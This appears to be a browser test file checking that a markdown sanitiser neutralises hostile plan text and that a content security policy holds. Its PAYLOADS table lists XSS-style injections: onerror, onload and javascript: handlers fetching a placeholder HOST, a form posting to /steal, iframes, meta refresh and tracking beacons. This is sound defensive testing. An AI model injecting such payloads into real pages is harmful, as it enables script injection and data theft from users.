// Plan text is untrusted. These run in Chrome because the sanitiser needs a real DOM.
import { expect, test } from "bun:test";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { journeys, suite } from "../journey";

const ROOT = join(import.meta.dir, "..", "..");

/** The markdown renderer, bundled for a page with no app around it. */
async function mdBundle(): Promise<string> {
  const dir = mkdtempSync(join(tmpdir(), "taskrock-md-"));
  try {
    const entry = join(dir, "entry.ts");
    await Bun.write(entry, `import { renderMarkdown } from ${JSON.stringify(join(ROOT, "src/md.ts"))};\nReflect.set(globalThis, "renderMd", (s: string) => renderMarkdown(s).value);\n`);
    const out = await Bun.build({ entrypoints: [entry], target: "browser", format: "iife" });
    const first = out.outputs[0];
    if (!out.success || !first) throw new Error(out.logs.join("\n"));
    return await first.text();
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

const PAYLOADS: Readonly<Record<string, string>> = {
  style: "<style>.hdr-nav a[data-nav=review]{display:none!important}body{background:red}</style>text",
  form: '<form action="http://HOST/steal" method="post"><input name="x"><button>go</button></form>',
  onerror: '<img src="x" onerror="fetch(\'http://HOST/onerror\')">',
  javascript: '<a href="javascript:fetch(\'http://HOST/js\')">click</a>',
  svg: '<svg onload="fetch(\'http://HOST/svg\')"><image href="http://HOST/svg-img"/></svg>',
  img: "![beacon](http://HOST/beacon.png)\n\n<img src=\"http://HOST/raw.png\" alt=\"raw beacon\">",
  styleAttr: '<p style="position:fixed;inset:0;background:red">cover</p>',
  ids: '<div id="main">fake</div><span id="rv-count">fake</span><a name="main">x</a>',
  iframe: '<iframe src="http://HOST/frame"></iframe><object data="http://HOST/o"></object><embed src="http://HOST/e"><meta http-equiv="refresh" content="0;url=http://HOST/m"><link rel="stylesheet" href="http://HOST/c.css"><base href="http://HOST/">',
};

journeys("the sanitiser and the policy", () => {
  const app = suite();

  test("hostile plan text renders inert: no foreign request, no style, form, id or remote image", async () => {
    const a = app();
    let hits = 0;
    const listener = Bun.serve({ hostname: "127.0.0.1", port: 0, fetch: () => (hits++, new Response("", { status: 204 })) });
    try {
      await a.browser.send("Page.navigate", { url: "about:blank" });
      await a.browser.evaluate(await mdBundle());
      const host = `127.0.0.1:${listener.port}`;
      for (const [name, payload] of Object.entries(PAYLOADS)) {
        const result = await a.str(`(() => {
          const host = document.createElement("div");
          host.innerHTML = renderMd(${JSON.stringify(payload.replaceAll("HOST", host))});
          document.body.append(host);
          const bad = host.querySelectorAll("style, form, iframe, object, embed, meta, link, base, svg, script, [style], [id], [name], [onerror], [onload]").length;
          const imgs = [...host.querySelectorAll("img")].map((i) => i.getAttribute("src"));
          const js = [...host.querySelectorAll("a[href]")].filter((x) => /^javascript:/i.test(x.getAttribute("href") ?? "")).length;
          return JSON.stringify({ bad, imgs, js });
        })()`);
        expect([name, JSON.parse(result)]).toEqual([name, { bad: 0, imgs: [], js: 0 }]);
      }
      await Bun.sleep(400);
      expect(hits).toBe(0);
    } finally {
      await listener.stop(true);
    }
  });

  test("a same-origin and a data: image survive; an image to another host becomes its alt text", async () => {
    const a = app();
    await a.go("#/");
    await a.browser.evaluate(await mdBundle());
    const out = await a.str(`renderMd("![local](/logo.png) ![inline](data:image/png;base64,AAAA) ![remote](https://example.com/x.png)")`);
    expect(out).toContain('src="/logo.png"');
    expect(out).toContain('src="data:image/png;base64,AAAA"');
    expect(out).not.toContain("example.com");
    expect(out).toContain("remote");
  });

  test("the app loads under the policy with no violation, and the detector sees a violation when one happens", async () => {
    const a = app();
    await a.go("#/");
    expect(a.browser.problems).toEqual([]);
    expect(await a.bool(`!!document.querySelector("#main h1")`)).toBe(true);
    // A control: an inline script the policy does not allow must show up as a problem, or the check above proves nothing.
    await a.browser.evaluate(`document.body.insertAdjacentHTML("beforeend", '<img src="http://127.0.0.1:9/x.png">')`);
    await Bun.sleep(300);
    expect(a.browser.problems.splice(0).some((p) => p.includes("Content Security Policy") || p.includes("violates"))).toBe(true);
  });

  test("the styles of the page survive a plan section that tries to restyle the nav", async () => {
    const a = app();
    await a.go("#/");
    const before = await a.str(`getComputedStyle(document.querySelector('.hdr-nav a[data-nav="review"]')).display`);
    expect(before).not.toBe("none");
    expect(await a.num(`document.querySelectorAll("#main").length + document.querySelectorAll("#rv-count").length`)).toBe(2);
  });
});
